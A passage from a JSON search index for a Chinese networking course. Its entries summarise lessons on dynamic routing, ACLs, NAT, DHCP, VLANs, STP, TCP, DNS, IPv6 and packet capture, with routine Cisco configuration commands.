  "k": " 第 7 课：动态路由 RIP 与 OSPF 二十台路由器， 静态路由要写几百条 ——让它们自己学。 这一课在整条路的哪里 第5课 路由基础 第6课 静态路由 第7课 动态路由 ← 你在这里 第8课 ACL 一、为什么需要动态路由 静态路由： 每台路由器都要手动写\"去每个网段怎么走\" → 10 台路由器 × 10 个网段 = 100 条 问题： ① 加一个网段，全网都要改 ② 某条链路断了，静态路由不会自动绕路 动态路由：路由器之间互相\"通报\"自己知道什么网段。 R1 告诉邻居：\"我这里有 192.168.1.0/24\" 邻居记下来，再告诉它的邻居…… 加网段自动扩散，断了自动撤销。 二、RIP：最简单的那种 原理 ：距离矢量——\"我离某个网段有几跳\"。 特点 说明 度量 跳数（经过几台路由器） 最大 15 跳 ，16 表示不可达 更新 每 30 秒广播整张表 收敛 慢（几分钟） 适合 小网络 ::: warn RIP 的硬伤 最大 15 跳 ——超过就认为不可达。 而且每 30 秒广播全表 ，网络一大就占带宽。 ::: 配置 bash router rip version 2 no auto summary network 192.168.1.0 network 192.168.2.0 network 后面写\"我要参与 RIP 的网段\" （主类网段，不带掩码）。 验证 bash "
 },
 {
  "t": "第 8 课：ACL",
  "s": "路由交换课程 · 标准/扩展、反掩码、顺序与方向",
  "u": "pages/route08-acl.html",
  "k": " 第 8 课：ACL 路由通了，但 谁都能访问谁 ——这不行。 这一课在整条路的哪里 第6课 静态路由 第7课 动态路由 第8课 ACL ← 你在这里 第9课 NAT 与 DHCP 一、为什么需要 ACL 现在的网络是这样： 财务（192.168.10.0/24）──── 路由器 ──── 服务器（192.168.30.0/24） 市场（192.168.20.0/24）───┘ 问题 ： 市场的人能直接访问财务服务器 所有人都能 ping 服务器 没法限制\"只有财务能进\" ACL（访问控制列表）= 规则清单：谁能访问谁。 二、两种 ACL 类型 编号 能匹配什么 标准 ACL 1~99 只看 源 IP 扩展 ACL 100~199 源、目的、协议、端口 ::: tip 放的位置 标准 ACL ：放在 靠近目的地 的接口 扩展 ACL ：放在 靠近源 的接口 原因：标准 ACL 只看源，放太近源头容易误杀。 ::: 三、反掩码：又一次 0 = 这一位必须匹配 1 = 这一位随便 想匹配 反掩码 一台主机 192.168.1.10 0.0.0.0 整个网段 192.168.10.0/24 0.0.0.255 所有 255.255.255.255 （或 any ） 和子网掩码恰好相反。 四、规则顺序（最重要） 从上往下逐条匹配 匹配到第一条就执行（permit 或 deny），后面不再看"
 },
 {
  "t": "第 9 课：NAT 与 DHCP",
  "s": "路由交换课程 · DORA、PAT、端口映射",
  "u": "pages/route09-nat.html",
  "k": " 第 9 课：NAT 与 DHCP 内网用的是 192.168.x.x ， 这个地址在互联网上是不存在的。 这一课在整条路的哪里 第7课 动态路由 第8课 ACL 第9课 NAT 与 DHCP ← 你在这里 第10课 综合实验 一、先说 DHCP：不用手动配 IP 第 2 课你手动给四台电脑配 IP。 如果 200 台呢？ DHCP 自动分配 ：电脑开机喊一声\"给我个地址\"，服务器给一个。 DHCP 四个包（DORA） 客户端 服务器 Discover（有 IP 吗） < Offer（这个行吗） Request（我要这个） < ACK（拿去吧） 包 意思 D iscover 我是新来的 O ffer 这个给你 R equest 我要这个 A CK 确认 配置（在路由器上） bash ip dhcp pool LAN network 192.168.10.0 255.255.255.0 default router 192.168.10.254 dns server 8.8.8.8 ! 排除不分配的地址（网关、服务器、打印机） ip dhcp excluded address 192.168.10.1 192.168.10.10 ::: danger 一定要排除网关 网关地址被分给某台电脑， 全网就瘫了 。 ::: 验证 PC 的 IP 配置选 DHCP ，等几秒，会拿到 192.1"
 },
 {
  "t": "第 10 课：综合实验",
  "s": "路由交换课程 · VLAN+路由+NAT+ACL+DHCP 全套",
  "u": "pages/route10-lab.html",
  "k": " 第 10 课：综合实验 前面九课都是拆开的。 这一课把它们拼成一个真实的小网络。 这一课在整条路的哪里 第8课 ACL 第9课 NAT 与 DHCP 第10课 综合实验 ← 终点 一、实验目标 Internet │ [R1 路由器] / \\ [SW1] [SW2] / \\ │ VLAN10 VLAN20 VLAN30 (办公) (技术) (服务器) 要做到六件事 ： 1. 三个 VLAN 互相隔离 2. 各 VLAN 之间能通（三层交换） 3. 所有 PC 自动获取 IP（DHCP） 4. 能访问外网（NAT） 5. 服务器只允许办公访问（ACL） 6. 全网互通验证 二、地址规划（先规划再动手） 区域 网段 网关 VLAN10 办公 192.168.10.0/24 .254 VLAN20 技术 192.168.20.0/24 .254 VLAN30 服务器 192.168.30.0/24 .254 R1 ↔ SW1 10.0.0.0/30 外网 200.1.1.0/24 ::: tip 为什么先规划 随手配，配到一半会发现地址冲突或掩码不对， 全部要重来 。 花五分钟列表格，省一小时返工。 ::: 三、第一步：VLAN 与 Trunk SW1（三层交换机） ： bash vlan 10 name OFFICE vlan 20 name TECH interface fa0/1 "
 },
 {
  "t": "网络基础",
  "s": "网络与路由交换 · OSI、IP、子网，考试必考",
  "u": "pages/17-network.html",
  "k": " 网络基础 考试第一道大题大概率在这。 先理解，再记。 ![七层背下来，网络就不怕](../assets/img/network.svg) 网络是什么 两台电脑连起来能互相发数据，就是一个最小的网络。 局域网（LAN） ：一个教室、一栋楼里的网络 广域网（WAN） ：城市之间、国家之间 互联网 = 最大的广域网 OSI 七层模型（必背） 层 名字 管什么 常见协议 7 应用层 你要做的事 HTTP、FTP、DNS 6 表示层 数据格式、加密 SSL/TLS 5 会话层 建立/维持会话 RPC 4 传输层 可靠传输 TCP 、 UDP 3 网络层 找路（跨网络） IP 、ICMP、路由协议 2 数据链路层 同一局域网内传输 Ethernet、 MAC 1 物理层 电信号、网线 — ::: tip 记法 应表会传网数物 ——\"应表会\"（应酬会面）\"传网数物\"（传网速误）。 实际做题更常用 TCP/IP 四层： 应用层 （OSI 的 5 7） 传输层 （OSI 的 4） 网络层 （OSI 的 3） 网络接口层（OSI 的 1 2） ::: 各层的设备 层 设备 靠什么转发 物理层 集线器 无脑广播 数据链路层 交换机 MAC 地址 网络层 路由器 IP 地址 TCP 和 UDP TCP UDP 连接 面向连接（三次握手） 无连接 可靠性 有确认、重传 不保证 速度 慢 快 用途 网页、文"
 },
 {
  "t": "交换机与 VLAN",
  "s": "网络与路由交换 · 把一个交换机切成多个网",
  "u": "pages/18-vlan.html",
  "k": " 交换机与 VLAN 一台交换机 = 一个大号集线器？不完全是。 它记得谁在哪。 交换机怎么工作 1. 收到一个数据帧，看它的 源 MAC → 记到 MAC 地址表（\"这个 MAC 在 3 号口\"） 2. 看 目的 MAC ： 表里有 → 只从那个口发出去（ 转发 ） 表里没有 → 从所有口发出去（ 泛洪 ） 目的就是发送方自己 → 丢弃 bash 思科查看 MAC 地址表 show mac address table ::: tip 为什么比集线器快 集线器是「一个口收到，所有口都发」，所有设备共享带宽。 交换机是「知道目的地在哪个口，只发那一个口」，这就是 隔离冲突域 。 ::: VLAN：把一台交换机切成几台 问题 ：如果公司里财务和研发接在同一台交换机上，广播包会互相影响，也不安全。 解决 ：划 VLAN，让它们 逻辑上变成两个网络 。 一台 24 口交换机 ├── VLAN 10（财务） 端口 1 8 └── VLAN 20（研发） 端口 9 16 两个 VLAN 之间 不能直接通信 ，就像两台独立的交换机。 两种端口 类型 用途 特点 Access 口 接电脑 只属于一个 VLAN Trunk 口 交换机< 交换机 能传多个 VLAN 的数据 Access 口配置 bash interface fastEthernet 0/1 switchport mode acces"
 },
 {
  "t": "路由基础",
  "s": "网络与路由交换 · 路由器怎么知道往哪走",
  "u": "pages/19-route.html",
  "k": " 路由基础 交换机看 MAC，路由器看 IP。 路由就是「去哪条路走」的决策。 路由表里有什么 bash show ip route C 192.168.1.0/24 is directly connected, FastEthernet0/0 S 10.0.0.0/8 [1/0] via 192.168.1.2 O 172.16.1.0/24 [110/2] via 192.168.1.2 标记 意思 C 直连（接口配了 IP 自动有） S 静态路由（手动加的） R RIP 学来的 O OSPF 学来的 路由器转发一个包的过程 1. 看目的 IP 2. 在路由表里找 匹配的网段 3. 有多条匹配 → 选 掩码最长 的那条（最长匹配原则） 4. 从对应接口发出去；不知道 → 丢弃（或走默认路由） 静态路由 bash ip route 192.168.2.0 255.255.255.0 10.0.0.2 读法： 要去 192.168.2.0/24 ，下一跳交给 10.0.0.2 。 默认路由 bash ip route 0.0.0.0 0.0.0.0 10.0.0.2 0.0.0.0/0 表示\"任何地址\"—— 去哪都不认识，就走它。 ::: tip 家里路由器就是这么配的 你家所有设备上网，最后一跳都指向路由器的默认路由，再由它交给运营商。 ::: 为什么会有环路 R1 → R2 →"
 },
 {
  "t": "RIP 与 OSPF",
  "s": "网络与路由交换 · 动态路由的两种思路",
  "u": "pages/20-dynamic.html",
  "k": " RIP 与 OSPF 动态路由 = 路由器之间自动交换路由信息 ，不用人手动写。 两种思路 距离矢量 链路状态 代表 RIP OSPF 知道什么 只听邻居说「我离目标几跳」 自己算整个网络的地图 比方 问路：别人说\"往前走三公里\" 手里有地图，自己算最近路线 RIP bash router rip version 2 no auto summary network 10.0.0.0 特点 值 度量 跳数（经过几台路由器） 最大跳数 15 （16 表示不可达） 更新周期 30 秒 全表更新 收敛速度 慢（分钟级） 适用 小型网络 ::: warn RIP 的三个缺点 ① 最大 15 跳，大网络直接不可达 ② 30 秒才更新一次，断了要等很久才知道 ③ 只看跳数，不看带宽——两条 100M 的线可能比一条 1G 的线更\"优\" ::: OSPF bash router ospf 1 network 10.0.0.0 0.0.0.255 area 0 特点 值 度量 开销 （和带宽成反比） 更新 触发式增量（拓扑变了才发） 分层 用 区域（area） 划分，area 0 是骨干 收敛 快（秒级） ::: tip 反掩码怎么算 OSPF 的 network 用的是 反掩码 （通配符掩码）： 想要 反掩码 /24（255.255.255.0） 0.0.0.255 /16 0.0.255.25"
 },
 {
  "t": "ACL、NAT、DHCP",
  "s": "网络与路由交换 · 放行、上网、自动分配 IP",
  "u": "pages/21-acl-nat.html",
  "k": " ACL、NAT、DHCP 三个\"让网络更好用\"的技术，考试都很爱考。 ACL：访问控制列表 作用：规定谁能访问谁。 就像门口的保安名单。 标准 ACL（只看源 IP） bash access list 10 permit 192.168.1.0 0.0.0.255 access list 10 deny any interface g0/0 ip access group 10 in 扩展 ACL（源 + 目的 + 协议 + 端口） bash access list 100 permit tcp 192.168.1.0 0.0.0.255 any eq 80 access list 100 deny ip any any interface g0/1 ip access group 100 out 编号范围 类型 1–99 标准 ACL 100–199 扩展 ACL ::: warn 两条铁律 ① 从上往下逐条匹配，命中即停 ——顺序错了结果就错 ② 末尾有一条隐式的 deny any ——所以一定要写放行规则 ::: ::: tip 应用方向 in = 数据 进入 接口时检查； out = 数据 离开 接口时检查。 标准 ACL 一般放靠近目的地，扩展 ACL 一般放靠近源。 ::: NAT：让内网电脑能上网 问题 ：家里十台设备，但运营商只给一个公网 IP。 解决 ：NAT "
 },
 {
  "t": "思科命令速查",
  "s": "网络与路由交换 · Packet Tracer 实验对着敲",
  "u": "pages/22-pt.html",
  "k": " 思科命令速查（Packet Tracer） 实验课对着敲， 先理解模式，再记命令。 一、PT 里有什么 类别 设备 路由器 2911、4331 交换机 2960、3560（三层） 终端 PC、笔记本、服务器 连接 直通线、交叉线、光纤、串口 二、三种基础操作 操作 怎么做 连线 点\"闪电\"图标 → 选线型 → 连两个设备 配置 点设备 → CLI 标签 测试 PC 的 Desktop → Command Prompt ::: warn 线选错连不通 同种设备（交换机↔交换机）： 交叉线 不同设备（PC↔交换机）： 直通线 PT 新版本可能自动适配，但考试要记清。 ::: 三、四种命令模式（最重要） 用户模式 Router ↓ enable 特权模式 Router ↓ configure terminal 全局配置模式 Router(config) ↓ interface fa0/0 接口配置模式 Router(config if) 提示符 模式 能干什么 用户 只能看少量信息 特权 看全部、保存、重启 (config) 全局 改全局配置 (config if) 接口 改某个接口 返回上级用 exit ，直接回特权用 end （或 Ctrl+Z ）。 四、常用命令分组 ① 基础 bash enable 进特权 configure terminal 进全局 hostname R1 改"
 },
 {
  "t": "子网划分详解",
  "s": "网络与路由交换 · 借位、块大小、VLSM、掩码速查",
  "u": "pages/115-subnet.html",
  "k": " 子网划分详解 考试必考， 而且真能用上。 ::: tip 前置知识 先看 [网络基础](17 network.html)。 ::: 一、先把二进制搞熟 IP 地址是 32 位，分四段，每段 8 位： 192 .168 .1 .10 11000000 .10101000 .00000001 .00001010 每段的范围是 0~255（8 位二进制）。 记住这几个数 二进制 十进制 10000000 128 11000000 192 11100000 224 11110000 240 11111000 248 11111100 252 11111110 254 11111111 255 二、掩码决定\"谁是网络、谁是主机\" IP: 192.168.1.10 掩码: 255.255.255.0 掩码里 1 的位数 = 网络位 ， 0 的位数 = 主机位 。 255.255.255.0 = 11111111.11111111.11111111.00000000 ↑ 24 个 1，8 个 0 所以是 /24 ，主机位 8 位 → 2⁸ = 256 个地址 。 三、三个必算的值 以 192.168.1.10/24 为例： 值 怎么算 结果 网络地址 主机位全 0 192.168.1.0 广播地址 主机位全 1 192.168.1.255 可用主机 2^主机位 − 2 254 减 2 是因为网"
 },
 {
  "t": "STP 生成树详解",
  "s": "网络与路由交换 · 选举四步、端口状态、RSTP",
  "u": "pages/116-stp.html",
  "k": " STP 生成树详解 交换机连成环， 网络会自己把自己淹死。 ::: tip 前置知识 先看 [交换机与 VLAN](18 vlan.html)。 ::: 一、问题：广播风暴 SW1 / \\ SW2 SW3 三台交换机连成环。一台电脑发广播： SW1 收到 → 从另外两个口发出 SW2 收到 → 又从另一个口发出 …… 包在环里无限循环，几秒钟内带宽被占满，全网瘫痪。 这叫广播风暴。 环路还会导致 MAC 地址表反复刷新（MAC 漂移）。 二、解决思路 逻辑上把环断开，物理上保留备份。 SW1 / SW2 SW3（这条被阻塞） SW3 那条链路平时\"关着\"，一旦主链路断了， 自动启用 。 这就是 STP（Spanning Tree Protocol）。 三、选举四步（背下来） 1. 选根桥（Root Bridge） → 优先级最小者；相同时 MAC 最小 2. 每个非根桥选根端口（Root Port） → 到根桥开销最小的口（每台只有一个） 3. 每条链路选指定端口（Designated Port） → 两端里开销较小的那个 4. 剩下的端口阻塞（Alternate） 四、优先级怎么比 优先级默认 32768，可以写成 32768 + VLAN ID 比如 VLAN 10 → 32778 数字越小越优先 改优先级： bash spanning tree vlan 10 priori"
 },
 {
  "t": "OSPF 详解",
  "s": "网络与路由交换 · 邻居状态、DR/BDR、区域、开销",
  "u": "pages/117-ospf.html",
  "k": " OSPF 详解 企业网最常用的动态路由协议， 考试也爱考。 ::: tip 前置知识 先看 [RIP 与 OSPF](20 dynamic.html)、[子网划分详解](115 subnet.html)。 ::: 一、为什么需要 OSPF RIP 的问题： 问题 说明 最大 15 跳 大网络直接不可达 30 秒整表更新 慢、占带宽 只看跳数 100M 和 1G 一样算一跳 收敛慢 断了要几分钟才反应过来 OSPF 解决了全部四个问题。 二、核心思想 ::: tip 一句话 每台路由器都拿到\"全网地图\"，然后自己算最短路。 ::: 1. 邻居发现（Hello 包） 2. 交换链路信息（LSA） 3. 各自构建相同的拓扑数据库（LSDB） 4. 用 Dijkstra 算法算最短路径树 5. 写入路由表 和 RIP 最大的区别：RIP 是\"听别人说\"，OSPF 是\"自己看地图\"。 三、五个包类型 类型 名字 作用 1 Hello 发现和维护邻居 2 DBD 数据库描述 3 LSR 请求缺失的 LSA 4 LSU 发送 LSA 5 LSAck 确认 四、邻居建立的七个状态 Down → Init → 2 Way → ExStart → Exchange → Loading → Full 状态 含义 Down 没收到 Hello Init 收到 Hello，但没看到自己 2 Way 互相看"
 },
 {
  "t": "NAT 深入",
  "s": "网络与路由交换 · 三种 NAT、PAT、端口映射",
  "u": "pages/127-nat.html",
  "k": " NAT 深入 一个公网 IP， 让全家上网。 ::: tip 前置知识 先看 [ACL、NAT、DHCP](21 acl nat.html)、[子网划分详解](115 subnet.html)。 ::: 一、为什么需要 NAT IPv4 地址只有约 43 亿个， 不够用。 而 IPv6 普及缓慢，所以： 内网用私有地址（可以重复使用） 出口时统一换成公网地址 私网地址段 ： 范围 掩码 10.0.0.0 ~ 10.255.255.255 /8 172.16.0.0 ~ 172.31.255.255 /12 192.168.0.0 ~ 192.168.255.255 /16 这些地址不能出现在公网上。 二、三种 NAT 类型 说明 场景 静态 NAT 一对一固定映射 内网服务器对外 动态 NAT 从地址池里分配 少量设备临时上网 PAT / NAPT 多对一，靠端口区分 家庭/公司上网 家用路由器用的就是 PAT （也叫地址端口转换）。 三、PAT 怎么工作 内网 192.168.1.10:5000 → 公网 1.2.3.4:10001 内网 192.168.1.11:5000 → 公网 1.2.3.4:10002 ↑ 靠端口区分 路由器维护一张转换表： 内网地址:端口 公网地址:端口 192.168.1.10:5000 1.2.3.4:10001 192.168.1.11:500"
 },
 {
  "t": "ACL 深入",
  "s": "网络与路由交换 · 反掩码、匹配顺序、方向",
  "u": "pages/128-acl.html",
  "k": " ACL 深入 网络的门禁系统， 规则顺序决定生死。 ::: tip 前置知识 先看 [ACL、NAT、DHCP](21 acl nat.html)。 ::: 一、两种 ACL 类型 编号范围 能匹配 标准 ACL 1~99, 1300~1999 只看 源 IP 扩展 ACL 100~199, 2000~2699 源、目的、协议、端口 标准 ACL 要放在靠近目的地的地方，扩展 ACL 放在靠近源的地方。 ::: tip 为什么 标准 ACL 只认源地址，放太近源头会误杀。 扩展 ACL 匹配精确，越早拦越省带宽。 ::: 二、通配符掩码（反掩码） 0 表示\"必须匹配\" 1 表示\"随便\" 想匹配 反掩码 192.168.1.10 一台 0.0.0.0 192.168.1.0/24 整个网段 0.0.0.255 192.168.0.0/16 0.0.255.255 所有 255.255.255.255（或 any） ::: warn 别和子网掩码搞混 子网掩码：1 是网络位。 反掩码： 0 才是要匹配的位 。 两者 按位取反 。 ::: 三、规则匹配顺序（最重要） 从上往下逐条匹配 匹配到第一条就执行（permit 或 deny），后面不再看 全都不匹配 → 默认拒绝（deny any） ::: danger 默认是拒绝 所以 最后一定要有一条 permit any （如果本意是放行"
 },
 {
  "t": "DHCP 深入",
  "s": "网络与路由交换 · DORA、租期、中继、欺骗防护",
  "u": "pages/129-dhcp.html",
  "k": " DHCP 深入 插上网线就能上网， 背后是它在干活。 ::: tip 前置知识 先看 [ACL、NAT、DHCP](21 acl nat.html)。 ::: 一、DHCP 干什么 自动给设备分配： IP 地址 子网掩码 默认网关 DNS 服务器 不用手动配，插上就能用。 二、四个报文（DORA） 客户端 服务器 DHCP Discover 我是新来的，有 IP 吗 < DHCP Offer 这个 IP 给你行吗 DHCP Request 我就要这个 < DHCP ACK 拿去吧 记法：DORA （Discover / Offer / Request / Acknowledgment） ::: tip 为什么是广播 客户端还没 IP，只能广播（255.255.255.255）。 这就是为什么 DHCP 只能在同一个广播域内工作 （跨网段要配中继）。 ::: 三、租期 IP 是\"租\"的，有期限（默认 24 小时）。 租期过半 → 客户端主动续租（Request） 租期 87.5% → 再试一次 都失败 → 重新 DORA 这就是为什么重启路由器后 IP 可能变。 四、配置（思科） bash ip dhcp pool LAN network 192.168.1.0 255.255.255.0 default router 192.168.1.1 dns server 8.8.8.8 "
 },
 {
  "t": "Packet Tracer 综合实验",
  "s": "网络与路由交换 · VLAN+路由+NAT+ACL+DHCP 全套",
  "u": "pages/130-pt-lab.html",
  "k": " Packet Tracer 综合实验 把 VLAN、路由、NAT、ACL、DHCP 串起来， 做一个完整的小网络。 ::: tip 前置知识 先看 [交换机与 VLAN](18 vlan.html)、[路由基础](19 route.html)、[NAT 深入](127 nat.html)、[DHCP 深入](129 dhcp.html)。 ::: 一、实验拓扑 Internet [R1 路由器] / \\ [SW1] [SW2] / \\ VLAN10 VLAN20 VLAN30 (办公) (技术) (服务器) 目标 ： 1. 三个 VLAN 隔离 2. 各 VLAN 能访问外网（NAT） 3. 服务器区只允许办公访问 4. 所有 PC 自动获取 IP 二、地址规划 设备/VLAN 网段 网关 VLAN10 办公 192.168.10.0/24 .1 VLAN20 技术 192.168.20.0/24 .1 VLAN30 服务器 192.168.30.0/24 .1 R1 与 SW 互联 10.0.0.0/30 外网 200.1.1.0/24 先规划再动手——这是好习惯。 三、第一步：VLAN 与 Trunk bash ! SW1 vlan 10 name OFFICE vlan 20 name TECH interface fa0/1 switchport mode access "
 },
 {
  "t": "TCP 深入",
  "s": "网络与路由交换 · 三次握手、四次挥手、拥塞控制",
  "u": "pages/159-tcp.html",
  "k": " TCP 深入 可靠传输、流控、拥塞控制—— 面试常客，也是理解网络的关键。 ::: tip 前置知识 先看 [网络基础](17 network.html)、[一次网页访问的完整过程](31 http.html)。 ::: 一、TCP 的特点 特点 说明 面向连接 先握手 可靠 确认 + 重传 有序 按序号重排 字节流 没有消息边界 全双工 双向同时传 对比 UDP ：无连接、不可靠、快、适合实时音视频/DNS。 二、三次握手 客户端 服务器 SYN (seq=x) 我想连 < SYN+ACK (seq=y, ack=x+1) 可以 ACK (ack=y+1) 好的 <===== 数据传输 ===== 为什么是三次 次数 问题 两次 服务器无法确认客户端收到了自己的 SYN 三次 双方都确认了收发能力 ✅ 四次 多余 三、四次挥手 客户端 服务器 FIN 我没数据要发了 < ACK 知道了 < FIN 我也发完了 ACK 好 等待 2MSL 后关闭 ::: tip 为什么是四次 TCP 是全双工， 两个方向要分别关闭 。 服务器收到 FIN 后可能还有数据要发，所以先 ACK，发完了再发自己的 FIN。 ::: 为什么等 2MSL 确保最后的 ACK 能到达 让旧连接的残留报文在网络中消失 这就是为什么服务器上有大量 TIME_WAIT 。 四、可靠传输怎么实现 机制 作用 序号 "
 },
 {
  "t": "HTTP/2、HTTP/3 与 WebSocket",
  "s": "网络与路由交换 · 多路复用、QUIC、实时推送",
  "u": "pages/160-http2.html",
  "k": " HTTP/2、HTTP/3 与 WebSocket 网页越来越快， 协议也在进化。 ::: tip 前置知识 先看 [TCP 深入](159 tcp.html)、[HTTP 缓存](112 http cache.html)。 ::: 一、HTTP/1.1 的问题 ① 每个请求一个连接（后来有 keep alive） ② 队头阻塞：前一个没回，后面等着 ③ 头部重复传输（每个请求都带一堆 Cookie、UA） ④ 明文头部，浪费带宽 浏览器只能开 6 个并发连接 ，多的排队。 二、HTTP/2 的改进 特性 说明 多路复用 一个连接上并行多个请求 头部压缩 HPACK，重复的头只传一次 二进制分帧 不再是文本，解析更快 服务器推送 服务端主动推资源（少用） HTTP/1.1：请求1 → 等 → 请求2 → 等 HTTP/2： 请求1、2、3 同时在一个连接上跑 ::: warn HTTP/2 也有队头阻塞 在 TCP 层面 ——一个包丢了，所有流都等。 这是 HTTP/3 要解决的。 ::: 三、HTTP/3 与 QUIC 基于 UDP，不是 TCP。 特性 好处 0 RTT 建连 更快 无队头阻塞 一条流丢了不影响别的 连接迁移 换 Wi Fi 不断线 现在大部分大站都支持了。 四、HTTP 版本对比 1.1 2 3 传输层 TCP TCP UDP(QUIC) 多路复用 ❌ ✅ "
 },
 {
  "t": "DNS 深入",
  "s": "网络与路由交换 · 递归/迭代、记录类型、TTL、劫持",
  "u": "pages/161-dns.html",
  "k": " DNS 深入 一个域名变成 IP， 中间发生了很多事。 ::: tip 前置知识 先看 [网络基础](17 network.html)、[域名、DNS 与建站](45 domain.html)。 ::: 一、递归查询 vs 迭代查询 你的电脑 → 本地 DNS（递归：你帮我查到底） 本地 DNS → 根服务器 → 顶级域 → 权威服务器（迭代：一层层问） 你的电脑只发一次请求，本地 DNS 负责跑腿。 二、解析的完整过程 1. 浏览器缓存 2. 系统缓存（ipconfig /displaydns 能看） 3. hosts 文件 4. 本地 DNS 服务器（运营商/8.8.8.8） 5. 根服务器（.） 6. 顶级域（.com） 7. 权威 DNS（example.com 的） 8. 返回并逐级缓存 三、记录类型 类型 作用 A 域名 → IPv4 AAAA 域名 → IPv6 CNAME 别名 → 另一个域名 MX 邮件服务器 TXT 验证、SPF NS 谁来管这个域 SRV 服务位置 四、TTL：缓存多久 TTL = 600 → 10 分钟内不再查询 TTL 场景 短（60~300） 可能频繁切换（故障转移） 长（3600+） 稳定不变 ::: warn 改 DNS 前先调小 TTL TTL 是 24 小时的话，改了要等一天才生效。 提前一天把 TTL 调到 300，再改。 :"
 },
 {
  "t": "IPv6 入门",
  "s": "网络与路由交换 · 地址格式、SLAAC、过渡技术",
  "u": "pages/162-ipv6.html",
  "k": " IPv6 入门 IPv4 地址不够用， IPv6 是答案。 ::: tip 前置知识 先看 [网络基础](17 network.html)、[子网划分详解](115 subnet.html)。 ::: 一、地址长什么样 IPv4: 192.168.1.1 32 位 IPv6: 2001:0db8:85a3::8a2e:0370:7334 128 位 128 位 ≈ 3.4×10³⁸ 个地址 （地球上每粒沙子都能分到）。 二、书写规则 规则 例子 8 组，每组 4 位十六进制 2001:0db8:0000:0000:0000:0000:0000:0001 省略前导 0 2001:db8:0:0:0:0:0:1 连续的 0 用 :: 代替（只能一次） 2001:db8::1 回环地址 ::1 三、地址类型 类型 前缀 说明 全球单播 2000::/3 公网地址（相当于公网 IP） 链路本地 fe80::/10 同一链路内通信 唯一本地 fc00::/7 私有地址（相当于 192.168） 组播 ff00::/8 一对多 回环 ::1 本机 ::: tip 不需要 NAT IPv6 地址足够多， 每台设备都能有公网地址 。 这也是安全挑战——防火墙更重要了。 ::: 四、和 IPv4 的区别 项 IPv4 IPv6 地址长度 32 位 128 位 配置 手动 / DHCP SLAAC "
 },
 {
  "t": "网络硬件",
  "s": "网络进阶 · 光猫、路由器、交换机、网线",
  "u": "pages/54-network-hardware.html",
  "k": " 网络硬件：那些盒子都是什么 家里那堆\"路由器、光猫、交换机\"， 很多人分不清。 ::: tip 前置知识 先看 [网络基础](17 network.html)，了解 IP 和子网。 ::: 一、光猫（ONU） 运营商给你的那个盒子。 作用：把光纤信号转成网线信号 通常带路由功能（能发 Wi Fi），但性能一般 后面的口： LAN1~LAN4 + 光纤口 ::: warn 光猫别乱动 里面有运营商的配置（VLAN、拨号账号）。 改错了会直接断网，还得报修。 ::: 二、路由器 管\"数据往哪走\"的设备。 功能 说明 分配 IP 内置 DHCP NAT 让全家共用一个公网 IP 发 Wi Fi 无线接入 防火墙 挡外网主动访问 家用路由器 = 路由 + 交换 + 无线AP，三合一。 三、交换机 只在一个局域网内转发。 交换机 路由器 看什么 MAC 地址 IP 地址 范围 同一网段 不同网段之间 能不能上网 不能（要路由器） 能 家里的路由器后面那 4 个 LAN 口， 本质就是一个 4 口交换机 。 四、网线 类型 速度 说明 超五类 (CAT5e) 1 Gbps 家用够 六类 (CAT6) 1~10 Gbps 推荐 七类 10 Gbps 家用没必要 水晶头接法 ：T568B 最常见（橙白、橙、绿白、蓝、蓝白、绿、棕白、棕）。 ::: tip 直通线 vs 交叉线 不同设备（电脑↔交"
 },
 {
  "t": "抓包入门",
  "s": "网络进阶 · 亲眼看一次真实的数据传输",
  "u": "pages/65-wireshark.html",
  "k": " 抓包入门 \"数据到底发了什么\"—— 抓一次就全明白了。 ::: tip 前置知识 先看 [一次网页访问的完整过程](31 http.html)。 ::: 一、抓包是什么 把网卡上流过的数据 录下来 ，逐条看。 二、装 Wireshark 官网下载，一路下一步。装的时候会问要不要装 Npcap （抓包驱动）， 必须装 。 三、第一次抓包 1. 选网卡（有流量的那个） 2. 点左上角蓝色鲨鱼鳍开始 3. 浏览器打开一个网站 4. 点红色方块停止 四、看什么 列 含义 No. 序号 Time 时间 Source / Destination 源/目的 IP Protocol 协议 Length 长度 Info 摘要 一个页面加载你会看到 DNS 查询 example.com TCP 三次握手（SYN / SYN,ACK / ACK） TLS 证书、密钥协商 HTTP GET / HTTP/1.1 TCP 数据传输 这就是\"网页是怎么打开的\"的实况录像。 五、三个必会过滤器 http 只看 HTTP dns 只看 DNS ip.addr == 192.168.1.1 只看某个 IP tcp.port == 443 只看 443 端口 http.request.method == \"POST\" 只看 POST ::: tip 过滤器救你命 不筛选的话，一秒钟几百条，根本看不过来。 先过滤，再"
 },
 {
  "t": "局域网实验",
  "s": "网络进阶 · 四个命令查清网络问题",
  "u": "pages/66-lan-lab.html",
  "k": " 局域网实验 不用模拟器， 用自己的电脑就能做不少实验。 一、先看自己的网络 bash ipconfig Windows ip addr Linux 关注三行： IPv4 地址 192.168.1.10 子网掩码 255.255.255.0 默认网关 192.168.1.1 网关通常就是路由器地址 ——浏览器输入它，能进管理页。 二、四个诊断命令 ① ping：通不通 bash ping 127.0.0.1 本机协议栈 ping 192.168.1.1 网关（局域网） ping 8.8.8.8 外网 ping www.baidu.com DNS 这四步是排查断网的标准顺序。 卡在哪 问题在哪 第一步就失败 网卡驱动 / 协议栈 第二步失败 局域网（网线、Wi Fi、路由器） 第三步失败 外网（宽带、光猫） 第四步失败 DNS ② tracert：走哪条路 bash tracert www.baidu.com Windows traceroute www.baidu.com Linux 每一跳是一台路由器。 哪一跳开始超时，问题就在那附近。 ③ arp：谁在这个网段 bash arp a 看 IP 和 MAC 的对应关系。 ④ nslookup：查 DNS bash nslookup www.baidu.com nslookup www.baidu.com 8.8.8.8 指定 DN"
 },
 {
  "t": "无线网络",
  "s": "网络进阶 · 2.4G/5G、信道、干扰",
  "u": "pages/67-wifi.html",
